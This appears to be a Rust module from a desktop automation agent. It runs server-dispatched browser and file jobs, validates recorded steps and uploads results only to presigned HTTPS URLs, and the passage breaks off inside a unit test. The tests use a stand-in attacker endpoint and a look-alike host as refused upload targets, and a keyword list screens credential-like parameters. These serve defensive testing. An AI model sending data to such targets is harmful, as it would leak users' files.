//! One job, from arrival to report.
//!
//! ```text
//!  job frame ─▶ translate ─▶ enforcer ─▶ extension (browser) / disk (file)
//!                             │ deny          │
//!                             ▼               ▼
//!                       report degraded   presigned PUT ─▶ report succeeded
//! ```
//!
//! Three properties this module exists to keep:
//!
//! * **Bytes never ride the control channel.** A result is uploaded straight to
//!   object storage with the presigned URL the server resolved into the job
//!   payload, and the report carries only `{object_key, sha256, bytes}` — the
//!   `EdgeJobResultRef` shape.
//! * **A job that needs a person is visibly waiting, not failed.** A session
//!   that has lapsed reports `status = degraded` with
//!   `degrade_reason = "login_required"` ([`LOGIN_REQUIRED`]), which is what
//!   puts "cần đăng nhập …" in front of the user and lets the shift continue
//!   afterwards instead of restarting.
//! * **An unknown job kind is refused, not attempted.** `file_write` and
//!   `desktop_action` have no implementation yet; they degrade with
//!   `unsupported_kind` so the server sees a resolvable state rather than a
//!   success that did nothing.
//!
//! The payload keys this module reads are listed in [`payload`]. They are the
//! server's side of a boundary that does not exist in a schema yet (the job
//! `payload` is `additionalProperties: true` by design), so every read is
//! optional-with-a-named-failure rather than an unwrap.

use std::path::PathBuf;

use sha2::Digest as _;
use url::Url;

use crate::contracts::{EdgeJob, EdgeJobResultRef, EdgeJobStatus};
use crate::enforcer::{Decision, JobRequest};
use crate::http::MAX_UPLOAD_BYTES;

pub mod form_result;

/// `degrade_reason` when the machine needs the person to sign in somewhere.
pub const LOGIN_REQUIRED: &str = "login_required";
/// `degrade_reason` when this build cannot run that kind of job.
pub const UNSUPPORTED_KIND: &str = "unsupported_kind";
/// `degrade_reason` when the browser extension is not connected.
pub const EXTENSION_MISSING: &str = "extension_missing";
/// `degrade_reason` when a person was asked and did not answer in time.
pub const APPROVAL_TIMEOUT: &str = "approval_timeout";

/// `error` when the app was killed while it was holding this job.
///
/// A **failure**, not a degrade. `degraded` means a person can clear the cause
/// and `POST /devices/jobs/{job_id}/retry` will put the job back in the outbox —
/// the server enumerates exactly which causes qualify
/// (`devices/jobs.py::RESOLVABLE_DEGRADE_REASONS`: a login, a folder grant, a
/// replacement laptop, an approval that lapsed). A restart is not one of them,
/// so reporting `degraded("host_restarted")` would park the run in a state
/// nobody is able to resolve. `failed` ends it with a reason within seconds of
/// the app reopening instead of at `timeout_at`, and the person re-runs it.
pub const HOST_RESTARTED: &str = "host_restarted";

/// `error` when this host could not write the job down, and therefore never
/// promised to keep it (see [`crate::journal`]).
pub const JOURNAL_UNWRITABLE: &str = "journal_unwritable";

/// Payload keys the server fills in. One module-level list, so the boundary is
/// reviewable in one place (handoff assumption A-4).
pub mod payload {
    /// Delegation level of the step (`0`–`5`).
    pub const LEVEL: &str = "level";
    /// Web origin a browser job may act on.
    pub const ORIGIN: &str = "origin";
    /// Desktop application id for `desktop_action`.
    pub const APP_ID: &str = "app_id";
    /// Recording to replay (`replay_web`).
    pub const RECORDING_ID: &str = "recording_id";
    /// Recorded steps to replay, in the canonical recording format.
    pub const STEPS: &str = "steps";
    /// Values substituted into the recorded steps at replay time.
    pub const DYNAMIC_PARAMS: &str = "dynamic_params";
    /// Absolute path a `file_read` job may read.
    pub const PATH: &str = "path";
    /// Folder a browser download must land in.
    pub const DOWNLOAD_DIR: &str = "download_dir";
    /// Presigned upload target: `{ "url": …, "object_key": … }`.
    pub const UPLOAD: &str = "upload";
    /// Where to start recording (`record_web`).
    pub const START_URL: &str = "start_url";
    /// `record.start` always records in a tab the extension opens (spec
    /// `cowork-recording-reliability` R-1). Set by the host, never by the server.
    pub const NEW_TAB: &str = "new_tab";
}

/// Failures of the runner. Each maps to a `degrade_reason` or an `error`.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum JobError {
    /// Refused by the local enforcer; carries the enforcer's reason.
    #[error("denied:{0}")]
    Denied(&'static str),
    /// The payload did not carry something the job needs.
    #[error("payload:{0}")]
    Payload(String),
    /// A presigned target this host will not upload to.
    #[error("upload_target:{0}")]
    UploadTarget(String),
    #[error("file:{0}")]
    File(String),
    #[error("{0}")]
    Degraded(&'static str),
}

impl JobError {
    /// Machine-readable code, without the detail suffix — the same convention
    /// the other host errors follow, so an IPC caller can branch on it.
    pub fn code(&self) -> &'static str {
        match self {
            Self::Denied(_) => "denied",
            Self::Payload(_) => "payload_invalid",
            Self::UploadTarget(_) => "upload_target_invalid",
            Self::File(_) => "file_unreadable",
            Self::Degraded(_) => "degraded",
        }
    }

    /// The `degrade_reason` to report, so one cause has one spelling.
    pub fn degrade_reason(&self) -> &str {
        match self {
            Self::Denied(reason) => reason,
            Self::Degraded(reason) => reason,
            Self::Payload(_) => "payload_invalid",
            Self::UploadTarget(_) => "upload_target_invalid",
            Self::File(_) => "file_unreadable",
        }
    }
}

/// Builds the enforcer's input from a dispatched job.
///
/// A job with **no** `level` is treated as the highest (5), not the lowest:
/// an unlabelled job must not slip under a `max_level` ceiling it was never
/// measured against.
pub fn job_request(job: &EdgeJob) -> JobRequest {
    let level = job
        .payload
        .get(payload::LEVEL)
        .and_then(|v| v.as_u64())
        .map(|v| v.min(5) as u8)
        .unwrap_or(5);
    let mut request = JobRequest::new(job.kind, level);
    request.origin = job
        .payload
        .get(payload::ORIGIN)
        .and_then(|v| v.as_str())
        .map(str::to_string);
    request.app_id = job
        .payload
        .get(payload::APP_ID)
        .and_then(|v| v.as_str())
        .map(str::to_string);
    if let Some(path) = job.payload.get(payload::PATH).and_then(|v| v.as_str()) {
        request.reads.push(PathBuf::from(path));
    }
    // R-13: only a confirm block that parses and hashes right may lift the level.
    request.write_confirm = crate::write_confirm::read_confirm(&job.payload).is_ok();
    // A confirm block that is THERE but does not read is a form submit we cannot
    // pause safely — never a plain replay (review Pass 2).
    request.confirm_invalid =
        job.payload.contains_key(crate::write_confirm::CONFIRM) && !request.write_confirm;
    // A browser job that downloads writes into the folder the server named, so
    // the grant check covers the download before the browser is told anything.
    if let Some(dir) = job
        .payload
        .get(payload::DOWNLOAD_DIR)
        .and_then(|v| v.as_str())
    {
        request.writes.push(PathBuf::from(dir));
    }
    request
}

/// Where a result is uploaded.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct UploadTarget {
    pub url: Url,
    pub object_key: String,
    /// The `Content-Type` the server **signed into** the presignature.
    ///
    /// `devices/artifacts.py::presign_put` signs `ContentType` whenever the step
    /// declared one and echoes it in `payload.upload.headers`; the signature
    /// then covers the header, so sending a different value gets an opaque 403
    /// from the object store. Defaults to [`DEFAULT_CONTENT_TYPE`] when the
    /// server signed no type.
    pub content_type: String,
}

/// What a result is uploaded as when the server signed no `Content-Type`.
pub const DEFAULT_CONTENT_TYPE: &str = "application/octet-stream";

/// Reads and validates `payload.upload`.
///
/// Two checks beyond "is it a URL": the scheme must be https (or http on the
/// loopback, for a local MinIO), and the URL must actually be **presigned**.
/// Without the second check a compromised core could name any endpoint and this
/// host would POST the user's file to it; with it, the target is limited to a
/// URL the object store itself signed for one key.
pub fn upload_target(job: &EdgeJob) -> Result<UploadTarget, JobError> {
    upload_target_at(job, payload::UPLOAD)
}

/// [`upload_target`] for another presigned member (`screenshot_upload`, R-6).
pub fn upload_target_at(job: &EdgeJob, key: &str) -> Result<UploadTarget, JobError> {
    let node = (job.payload.get(key)).ok_or_else(|| JobError::Payload("upload_missing".into()))?;
    let raw = node
        .get("url")
        .and_then(|v| v.as_str())
        .ok_or_else(|| JobError::Payload("upload_url_missing".into()))?;
    let object_key = node
        .get("object_key")
        .and_then(|v| v.as_str())
        .filter(|k| !k.is_empty())
        .ok_or_else(|| JobError::Payload("upload_object_key_missing".into()))?
        .to_string();
    let url = Url::parse(raw).map_err(|e| JobError::UploadTarget(format!("parse:{e}")))?;
    let host = url
        .host_str()
        .ok_or_else(|| JobError::UploadTarget("no_host".into()))?;
    match url.scheme() {
        "https" => {}
        // Plain http only where the connection provably ends on this machine —
        // one definition, shared with `http::put_bytes`, which applies the same
        // rule a second time. The sandbox mints `http://s3.agentos.test:8080`,
        // a name this host pins to the loopback itself.
        "http" if crate::http::is_loopback_target(host) => {}
        scheme => return Err(JobError::UploadTarget(format!("scheme:{scheme}"))),
    }
    if !is_presigned(&url) {
        return Err(JobError::UploadTarget("not_presigned".into()));
    }
    Ok(UploadTarget {
        url,
        object_key,
        content_type: signed_content_type(node),
    })
}

/// The `Content-Type` out of `payload.upload.headers`, matched
/// case-insensitively because header names are not case-sensitive and the key
/// travels as plain JSON.
fn signed_content_type(node: &serde_json::Value) -> String {
    node.get("headers")
        .and_then(|h| h.as_object())
        .and_then(|headers| {
            headers
                .iter()
                .find(|(key, _)| key.eq_ignore_ascii_case("content-type"))
                .and_then(|(_, value)| value.as_str())
        })
        .filter(|value| !value.trim().is_empty())
        .unwrap_or(DEFAULT_CONTENT_TYPE)
        .to_string()
}

/// `true` when the URL carries an object-store presignature.
///
/// Covers SigV4 (`X-Amz-Signature`, what MinIO and S3 emit) and the older
/// query-auth form. Case-insensitive, because the parameter case is not
/// guaranteed across implementations.
fn is_presigned(url: &Url) -> bool {
    url.query_pairs().any(|(key, _)| {
        let key = key.to_ascii_lowercase();
        key == "x-amz-signature" || key == "signature"
    })
}

/// Lower-case hex SHA-256 — the `EdgeJobSha256Hex` form.
pub fn sha256_hex(bytes: &[u8]) -> String {
    sha2::Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// Builds the `result_ref` for an uploaded artifact.
pub fn result_ref(target: &UploadTarget, bytes: &[u8]) -> Result<EdgeJobResultRef, JobError> {
    if bytes.len() > MAX_UPLOAD_BYTES {
        return Err(JobError::File(format!("too_large:{}", bytes.len())));
    }
    serde_json::from_value(serde_json::json!({
        "object_key": target.object_key,
        "sha256": sha256_hex(bytes),
        "bytes": bytes.len(),
    }))
    .map_err(|e| JobError::Payload(format!("result_ref:{e}")))
}

/// The terminal (or progress) report for a job, in the one body both directions
/// use.
///
/// Deliberately a *copy* of the dispatched job with the outcome filled in: the
/// server matches on `(run_id, step_id)` and re-reads `kind`/`payload`, so
/// inventing a slimmer shape here would be a second job schema.
pub fn report(
    job: &EdgeJob,
    status: EdgeJobStatus,
    outcome: Outcome,
    policy_version: Option<u64>,
    decision_hash: Option<String>,
) -> EdgeJob {
    let mut reported = job.clone();
    reported.status = status;
    reported.result_ref = outcome.result_ref;
    reported.error = outcome.error;
    reported.degrade_reason = outcome.degrade_reason;
    reported.policy_version = policy_version.and_then(std::num::NonZeroU64::new);
    reported.decision_hash =
        decision_hash.and_then(|hash| serde_json::from_value(serde_json::Value::String(hash)).ok());
    reported.finished_at = match status {
        EdgeJobStatus::Succeeded
        | EdgeJobStatus::Failed
        | EdgeJobStatus::Degraded
        | EdgeJobStatus::Cancelled => Some(chrono::Utc::now()),
        _ => None,
    };
    if status == EdgeJobStatus::Running && reported.started_at.is_none() {
        reported.started_at = Some(chrono::Utc::now());
    }
    reported
}

/// The terminal report for a job this host will not carry to an outcome.
///
/// One builder for the two cases that are not an attempt at all — the previous
/// process died while holding the job ([`HOST_RESTARTED`]), or this one could
/// not write it down and so never promised to keep it ([`JOURNAL_UNWRITABLE`]) —
/// so the text the server stores and a person reads has exactly one spelling.
///
/// `policy_version` and `decision_hash` are `None` on purpose: no decision was
/// taken, and inventing evidence for a job that never ran would be worse than
/// having none. `error` is always set, which is what the server requires of a
/// `failed` report (`devices/jobs.py::report`).
pub fn aborted(job: &EdgeJob, reason: &str) -> EdgeJob {
    report(
        job,
        EdgeJobStatus::Failed,
        Outcome::failed(reason),
        None,
        None,
    )
}

/// What a finished attempt produced.
///
/// No `PartialEq`: `EdgeJobResultRef` is a generated type without one, and a
/// hand-written impl here would be a second definition of "the same result".
#[derive(Debug, Clone, Default)]
pub struct Outcome {
    pub result_ref: Option<EdgeJobResultRef>,
    pub error: Option<String>,
    pub degrade_reason: Option<String>,
}

impl Outcome {
    pub fn success(result_ref: EdgeJobResultRef) -> Self {
        Self {
            result_ref: Some(result_ref),
            ..Self::default()
        }
    }

    /// A job waiting on a person. `error` stays empty: this is not a failure.
    pub fn degraded(reason: &str) -> Self {
        Self {
            degrade_reason: Some(reason.to_string()),
            ..Self::default()
        }
    }

    /// A genuine failure. The reason is redacted by the caller before it lands
    /// here — it is stored and shown to a person.
    pub fn failed(error: impl Into<String>) -> Self {
        Self {
            error: Some(error.into()),
            ..Self::default()
        }
    }
}

/// Maps a decision to a terminal report, or `None` when the job may proceed.
pub fn refusal(decision: &Decision) -> Option<(EdgeJobStatus, Outcome)> {
    match decision {
        Decision::Allow | Decision::Ask { .. } | Decision::Confirm => None,
        Decision::Deny { reason } => Some((EdgeJobStatus::Degraded, Outcome::degraded(reason))),
    }
}

/// Which kinds this build can actually run (one list, with the runners).
pub use crate::job_kinds::is_supported;

/// Reads the body of a `replay.done` / `record.done` frame into an outcome.
///
/// The extension reports `status` plus either a recording (`steps`) or a
/// description of the file Chrome downloaded; a `login_required` status is what
/// turns into the degrade the user can resolve.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ExtensionOutcome {
    /// Finished; `download` describes the file Chrome wrote, if any; `result`
    /// is what `read_text` steps read back (R-8, `form_result`). Never both.
    Done {
        download: Option<DownloadReport>,
        result: Option<serde_json::Map<String, serde_json::Value>>,
    },
    /// A recording, in the canonical recorded-steps format.
    ///
    /// `notice` is set when the session ended early but the steps were kept
    /// (`canceled_by_user`, `tab_closed` — spec `cowork-recording-reliability`
    /// R-5), so the window can say why instead of a plain "đã dừng".
    Recorded {
        steps: serde_json::Value,
        notice: Option<String>,
    },
    /// The page wants a human to sign in.
    LoginRequired {
        system: Option<String>,
    },
    Failed {
        reason: String,
    },
}

/// What the extension says Chrome downloaded (AD-1).
///
/// A *claim*, not an instruction: `crate::downloads::accept_downloaded` refuses
/// a path outside the user's download folder and a size that does not match.
/// The path never leaves this machine — the server gets the uploaded object's
/// key and digest, not a local filesystem layout.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DownloadReport {
    /// `chrome.downloads.DownloadItem.id`, carried for traceability.
    pub id: i64,
    /// `DownloadItem.filename` — an absolute local path.
    pub path: PathBuf,
    /// `DownloadItem.fileSize` — what the file on disk must measure.
    pub bytes: u64,
}

/// Parses `body.download`.
///
/// Every field is required, and a missing or mistyped one is an **error**, not
/// an absent download. The difference matters: treating a malformed report as
/// "nothing was downloaded" would report the step as succeeded with no
/// artifact, which is the silent-wrong this boundary exists to prevent. An
/// older extension build that still sends a bare string lands here too, and
/// says so instead of half-working.
pub fn read_download_report(value: &serde_json::Value) -> Result<DownloadReport, &'static str> {
    let object = value.as_object().ok_or("download_report_not_object")?;
    let id = object
        .get("id")
        .and_then(|v| v.as_i64())
        .ok_or("download_report_id")?;
    let path = object
        .get("path")
        .and_then(|v| v.as_str())
        .filter(|p| !p.is_empty())
        .ok_or("download_report_path")?;
    let bytes = object
        .get("bytes")
        .and_then(|v| v.as_u64())
        .ok_or("download_report_bytes")?;
    Ok(DownloadReport {
        id,
        path: PathBuf::from(path),
        bytes,
    })
}

/// A recording's `notice`, passed through only when it is a **code**
/// (`[a-z0-9_:]`, ≤ 64 chars). The window maps codes to its own copy; anything
/// else — free text, a URL, a page title — must not ride into the UI, so it is
/// dropped and logged rather than shown.
pub fn read_notice_code(value: Option<&serde_json::Value>) -> Option<String> {
    let raw = value?.as_str()?;
    let is_code = !raw.is_empty()
        && raw.len() <= 64
        && raw
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_' || c == ':');
    if is_code {
        Some(raw.to_string())
    } else {
        crate::edge::observe("record_stop", "notice_dropped:not_a_code");
        None
    }
}

pub fn read_extension_outcome(
    body: &serde_json::Map<String, serde_json::Value>,
) -> ExtensionOutcome {
    match body.get("status").and_then(|v| v.as_str()) {
        Some("success") => {
            if let Some(steps) = body.get(payload::STEPS) {
                return ExtensionOutcome::Recorded {
                    steps: steps.clone(),
                    notice: read_notice_code(body.get("notice")),
                };
            }
            form_result::read_done(body)
        }
        Some("login_required") => ExtensionOutcome::LoginRequired {
            system: body
                .get("system")
                .and_then(|v| v.as_str())
                .map(str::to_string),
        },
        Some("failed") => ExtensionOutcome::Failed {
            reason: body
                .get("reason")
                .and_then(|v| v.as_str())
                .unwrap_or("unknown")
                .to_string(),
        },
        // No status at all is a protocol failure, not a success.
        other => ExtensionOutcome::Failed {
            reason: format!("status:{}", other.unwrap_or("missing")),
        },
    }
}

/// `action` values a recorded step may carry.
///
/// The canonical list is `RECORDED_STEP_SCHEMA.action.enum`
/// (`services/runtime/skill_types/_schemas.py`); it is mirrored here because
/// the host refuses to persist a recording the server would reject, and pinned
/// against the Python source by `tests/native_bridge.rs` so the two cannot
/// drift silently.
pub const RECORDED_ACTIONS: &[&str] = &[
    "navigate",
    "click",
    "input",
    "select",
    "wait",
    "download",
    "wait_manual",
    "new_page",
    "close_page",
    "hover",
    "__login_phase_end",
    "read_text",
];

/// Selector strategies a recorded step may use
/// (`RECORDED_STEP_SCHEMA.selectors.items.strategy.enum`).
pub const SELECTOR_STRATEGIES: &[&str] = &[
    "data-testid",
    "aria-label",
    "role-name",
    "text",
    "css",
    "xpath",
];

/// Schemes a `navigate` step may carry.
///
/// The schema types `url` as a plain string, so this is the only gate between a
/// recording and `Page.navigate` in the person's signed-in tab. A `javascript:`
/// URL there is script execution in that session, and `file:`/`data:` are a
/// local read and an attacker-controlled document; the pack's
/// `allowlist.origins` does not cover it, because the enforcer checks
/// `payload.origin` and never the step's own URL. Keeping the list to the two
/// web schemes costs nothing — the recorder only ever writes `location.href` of
/// a portal — and the extension refuses the same shapes
/// (`apps/cowork-extension/src/steps.ts`), so neither side relies on the other.
pub const NAVIGABLE_SCHEMES: &[&str] = &["http", "https"];

/// `true` when `raw` is a URL a `navigate` step may be replayed against.
pub fn is_navigable_url(raw: &str) -> bool {
    Url::parse(raw)
        .map(|url| NAVIGABLE_SCHEMES.contains(&url.scheme()))
        .unwrap_or(false)
}

/// Most steps one recording may carry. A runaway recorder (a page with a
/// mousemove handler) must not be able to push an unbounded array through the
/// host into the database.
pub const MAX_RECORDED_STEPS: usize = 2000;

/// Validates steps against the canonical recorded-step shape before they are
/// persisted or uploaded.
///
/// Checked here rather than trusted because the steps come from the browser
/// extension — the one component that reads the page. An empty recording is a
/// failure, not an empty success: persisting it would create a skill that does
/// nothing.
pub fn validate_recorded_steps(
    steps: &serde_json::Value,
) -> Result<Vec<serde_json::Value>, JobError> {
    let array = steps
        .as_array()
        .ok_or_else(|| JobError::Payload("steps_not_array".into()))?;
    if array.is_empty() {
        return Err(JobError::Payload("steps_empty".into()));
    }
    if array.len() > MAX_RECORDED_STEPS {
        return Err(JobError::Payload(format!("steps_too_many:{}", array.len())));
    }
    for (index, step) in array.iter().enumerate() {
        let object = step
            .as_object()
            .ok_or_else(|| JobError::Payload(format!("step_{index}_not_object")))?;
        match object.get("seq").and_then(|v| v.as_u64()) {
            Some(_) => {}
            None => return Err(JobError::Payload(format!("step_{index}_seq"))),
        }
        match object.get("action").and_then(|v| v.as_str()) {
            Some(action) if RECORDED_ACTIONS.contains(&action) => {
                // A `navigate` step is the one field in a recording that is
                // *executed* as a URL, so it is checked here rather than
                // trusted: see [`NAVIGABLE_SCHEMES`].
                if action == "navigate" {
                    match object.get("url").and_then(|v| v.as_str()) {
                        Some(url) if is_navigable_url(url) => {}
                        Some(_) => {
                            return Err(JobError::Payload(format!("step_{index}_url_scheme")));
                        }
                        None => return Err(JobError::Payload(format!("step_{index}_url"))),
                    }
                }
            }
            Some(action) => {
                return Err(JobError::Payload(format!("step_{index}_action:{action}")));
            }
            None => return Err(JobError::Payload(format!("step_{index}_action"))),
        }
        form_result::check_read_text_step(index, object)?;
        if let Some(selectors) = object.get("selectors") {
            let selectors = selectors
                .as_array()
                .ok_or_else(|| JobError::Payload(format!("step_{index}_selectors")))?;
            for selector in selectors {
                let strategy = selector
                    .get("strategy")
                    .and_then(|v| v.as_str())
                    .ok_or_else(|| JobError::Payload(format!("step_{index}_strategy")))?;
                if !SELECTOR_STRATEGIES.contains(&strategy) {
                    return Err(JobError::Payload(format!(
                        "step_{index}_strategy:{strategy}"
                    )));
                }
                if selector.get("value").and_then(|v| v.as_str()).is_none() {
                    return Err(JobError::Payload(format!("step_{index}_selector_value")));
                }
            }
        }
    }
    Ok(array.clone())
}

/// Payload keys the extension is told about, and no others.
///
/// Notably **not** [`payload::UPLOAD`]: the presigned URL stays in this host.
/// The extension drives a browser in the person's own session, so a presigned
/// PUT in there would be a credential handed to the component with the widest
/// exposure (SDD ch.4 §4.4 "không nhận presigned URL").
///
/// Also **not** [`payload::DOWNLOAD_DIR`] (AD-1). It used to be forwarded
/// because the extension was expected to point Chrome at it, which no extension
/// can do — neither `Browser.setDownloadBehavior` nor
/// `Page.setDownloadBehavior` is reachable from a tab-scoped `chrome.debugger`
/// session, and `chrome.downloads` refuses absolute paths. Sending a folder the
/// receiver cannot honour is worse than not sending it: it reads as a promise.
/// The folder is now this host's business — it verifies the reported download
/// and moves it there (`runtime::upload_download`), and the enforcer still
/// checks it as a write before the browser is told anything.
pub const EXTENSION_PAYLOAD_KEYS: &[&str] = &[
    payload::ORIGIN,
    payload::STEPS,
    payload::RECORDING_ID,
    payload::DYNAMIC_PARAMS,
    payload::START_URL,
];

/// Builds the `replay.start` / `record.start` body for the extension.
pub fn browser_request_body(job: &EdgeJob) -> serde_json::Map<String, serde_json::Value> {
    let mut body = serde_json::Map::new();
    body.insert("job_id".into(), serde_json::json!(job.job_id.as_str()));
    for key in EXTENSION_PAYLOAD_KEYS {
        if let Some(value) = job.payload.get(*key) {
            body.insert((*key).to_string(), value.clone());
        }
    }
    body
}

/// The note when a RECORDING stops at a login page (no job, no step yet).
pub fn record_login_notice(system: Option<&str>) -> String {
    match system.map(str::trim).filter(|s| !s.is_empty()) {
        Some(name) => format!("Cần đăng nhập {name}"),
        None => "Cần đăng nhập hệ thống".to_string(),
    }
}

/// Suffix the server's compiler gives a device step (`<node>__device`,
/// `services/runtime/ai/device_step.py`); the person knows the node, not the suffix.
const DEVICE_STEP_SUFFIX: &str = "__device";

/// Parameter names never echoed into a notice. The server already refuses
/// credentials in `dynamic_params` (`param_invalid`); this is the second lock,
/// because a notification is shown on screen and kept by the OS.
const SECRET_PARAM_HINTS: &[&str] = &[
    "pass",
    "pwd",
    "captcha",
    "otp",
    "token",
    "secret",
    "cookie",
    "credential",
];

/// How many step parameters a notice names, and how long each value may be.
const NOTICE_PARAMS_MAX: usize = 2;
const NOTICE_VALUE_MAX_CHARS: usize = 40;

/// The notification text when a job stops for a login (R-6):
/// "Đăng nhập <portal> để chạy tiếp bước <step> (<param> <value>)".
///
/// The portal is the job's server-owned `origin` host, plus the name the page
/// gave (`system`) when there is one; the step is the job's step id and its
/// fixed parameters (e.g. `mst`), so a person running the same step for ten
/// tax codes knows which one is waiting. Secret-looking keys are never named.
pub fn login_notice(job: &EdgeJob, system: Option<&str>) -> String {
    let host = job
        .payload
        .get(payload::ORIGIN)
        .and_then(|v| v.as_str())
        .and_then(|origin| Url::parse(origin).ok())
        .and_then(|url| url.host_str().map(str::to_string));
    let system = system.map(str::trim).filter(|s| !s.is_empty());
    let target = match (system, host) {
        (Some(name), Some(host)) if name != host => format!("{name} ({host})"),
        (Some(name), _) => name.to_string(),
        (None, Some(host)) => host,
        (None, None) => "hệ thống".to_string(),
    };
    let raw_step = job.step_id.as_str();
    let step = raw_step
        .strip_suffix(DEVICE_STEP_SUFFIX)
        .unwrap_or(raw_step);
    let params = notice_params(job);
    if params.is_empty() {
        format!("Đăng nhập {target} để chạy tiếp bước {step}")
    } else {
        format!("Đăng nhập {target} để chạy tiếp bước {step} ({params})")
    }
}

/// `mst 0101234567, ky 2026-09` — the job's scalar parameters a person may
/// recognise, bounded, with secret-looking keys skipped.
fn notice_params(job: &EdgeJob) -> String {
    let Some(params) = job
        .payload
        .get(payload::DYNAMIC_PARAMS)
        .and_then(|v| v.as_object())
    else {
        return String::new();
    };
    params
        .iter()
        .filter(|(key, _)| {
            let key = key.to_ascii_lowercase();
            key != "pin" && !SECRET_PARAM_HINTS.iter().any(|hint| key.contains(hint))
        })
        .filter_map(|(key, value)| {
            let value = value.as_str()?.trim();
            let clean = !value.is_empty()
                && value.chars().count() <= NOTICE_VALUE_MAX_CHARS
                && !value.chars().any(char::is_control);
            clean.then(|| format!("{key} {value}"))
        })
        .take(NOTICE_PARAMS_MAX)
        .collect::<Vec<_>>()
        .join(", ")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::contracts::EdgeJobKind;
    use crate::enforcer::GRANT_MISS;

    fn job(kind: &str, payload: serde_json::Value) -> EdgeJob {
        serde_json::from_value(serde_json::json!({
            "job_id": "ej_9f1c2d3e4a5b",
            "run_id": "run_2026w42_0137",
            "step_id": "download-bang-ke",
            "kind": kind,
            "payload": payload,
            "status": "queued",
            "timeout_at": "2026-10-17T09:00:00Z",
        }))
        .expect("fixture job")
    }

    #[test]
    fn an_unlabelled_job_is_treated_as_the_highest_level() {
        // RED when the default becomes 0: a job the server did not label would
        // pass under any max_level ceiling.
        let request = job_request(&job("file_read", serde_json::json!({})));
        assert_eq!(request.level, 5);
        let labelled = job_request(&job("file_read", serde_json::json!({ "level": 2 })));
        assert_eq!(labelled.level, 2);
        // A level beyond the enum is clamped, not wrapped.
        let silly = job_request(&job("file_read", serde_json::json!({ "level": 99 })));
        assert_eq!(silly.level, 5);
    }

    #[test]
    fn the_download_folder_is_checked_as_a_write_before_the_browser_is_told_anything() {
        let request = job_request(&job(
            "replay_web",
            serde_json::json!({
                "level": 1,
                "origin": "https://hoadondientu.gdt.gov.vn",
                "download_dir": "/Users/an/Downloads",
            }),
        ));
        assert_eq!(
            request.origin.as_deref(),
            Some("https://hoadondientu.gdt.gov.vn")
        );
        assert_eq!(request.writes, vec![PathBuf::from("/Users/an/Downloads")]);
        assert!(request.reads.is_empty());
        assert_eq!(
            request.effect(),
            crate::contracts::EdgeFrameEffect::Write,
            "a download leaves a mark, so it is a write effect"
        );
    }

    #[test]
    fn a_file_read_job_declares_its_path_as_a_read() {
        let request = job_request(&job(
            "file_read",
            serde_json::json!({ "level": 0, "path": "/Users/an/Downloads/sao-ke.xlsx" }),
        ));
        assert_eq!(
            request.reads,
            vec![PathBuf::from("/Users/an/Downloads/sao-ke.xlsx")]
        );
        assert_eq!(request.effect(), crate::contracts::EdgeFrameEffect::Read);
    }

    #[test]
    fn an_upload_target_must_be_presigned_https() {
        let ok = upload_target(&job(
            "file_read",
            serde_json::json!({ "upload": {
                "url": "https://minio.agentos.test/bucket/runs/run_1/out.csv?X-Amz-Signature=abc123",
                "object_key": "runs/run_1/out.csv",
            }}),
        ))
        .expect("a presigned https target");
        assert_eq!(ok.object_key, "runs/run_1/out.csv");

        // A local MinIO over the loopback is allowed; anything else is not.
        assert!(
            upload_target(&job(
                "file_read",
                serde_json::json!({ "upload": {
                    "url": "http://127.0.0.1:9000/bucket/out.csv?X-Amz-Signature=abc",
                    "object_key": "out.csv",
                }}),
            ))
            .is_ok()
        );

        for (url, why) in [
            // RED when the presign check is dropped: a compromised core could
            // name any endpoint and this host would send the user's file there.
            ("https://attacker.example/collect", "not presigned"),
            (
                "http://minio.example/bucket/out.csv?X-Amz-Signature=a",
                "plain http off loopback",
            ),
            (
                "ftp://minio.example/out.csv?X-Amz-Signature=a",
                "wrong scheme",
            ),
            ("not a url", "unparseable"),
        ] {
            let err = upload_target(&job(
                "file_read",
                serde_json::json!({ "upload": { "url": url, "object_key": "out.csv" } }),
            ))
            .expect_err(&format!("{url} must be refused: {why}"));
            assert_eq!(err.degrade_reason(), "upload_target_invalid", "{url}");
        }
    }

    // The sandbox pin exists only in the `local` channel build (release_channel, cowork_sandbox).
    #[cfg(cowork_sandbox)]
    #[test]
    fn the_sandbox_presigned_host_is_reachable_because_it_is_the_loopback() {
        // RED when the scheme check goes back to loopback LITERALS. The kind
        // sandbox signs `AGENTOS_S3_EXTERNAL_URL=http://s3.agentos.test:8080`
        // (infra/helm/agentos-{api,worker}/values-local.yaml) and the host pins
        // that name to 127.0.0.1 itself, so it is the same machine — while a
        // literal-only check refused every machine upload as `scheme:http`
        // before a byte left, which is the one hop DE O-3 is made of.
        let target = upload_target(&job(
            "file_read",
            serde_json::json!({ "upload": {
                "url": "http://s3.agentos.test:8080/agentos-artifacts/edge/out.csv?X-Amz-Signature=abc",
                "object_key": "edge/out.csv",
            }}),
        ))
        .expect("the sandbox object store is this machine's loopback");
        assert_eq!(target.object_key, "edge/out.csv");
        // The signed authority keeps its port: SigV4 covers the Host header.
        assert_eq!(target.url.host_str(), Some("s3.agentos.test"));
        assert_eq!(target.url.port(), Some(8080));

        // And a near-miss name is still refused, so the exception is the pinned
        // list rather than "anything that looks sandbox-ish".
        assert_eq!(
            upload_target(&job(
                "file_read",
                serde_json::json!({ "upload": {
                    "url": "http://s3.agentos.test.attacker.tld/b/out.csv?X-Amz-Signature=a",
                    "object_key": "out.csv",
                }}),
            ))
            .unwrap_err()
            .to_string(),
            "upload_target:scheme:http"
        );
    }

    #[test]
    fn a_missing_upload_target_is_named_not_guessed() {
        for payload in [
            serde_json::json!({}),
            serde_json::json!({ "upload": {} }),
            serde_json::json!({ "upload": { "url": "https://m.test/x?X-Amz-Signature=a" } }),
        ] {
            let err = upload_target(&job("file_read", payload)).unwrap_err();
            assert_eq!(err.degrade_reason(), "payload_invalid");
        }
    }

    #[test]
    fn the_result_ref_carries_a_hash_and_a_size_but_never_the_bytes() {
        let target = UploadTarget {
            url: Url::parse("https://m.test/x?X-Amz-Signature=a").unwrap(),
            object_key: "runs/run_1/out.csv".into(),
            content_type: DEFAULT_CONTENT_TYPE.into(),
        };
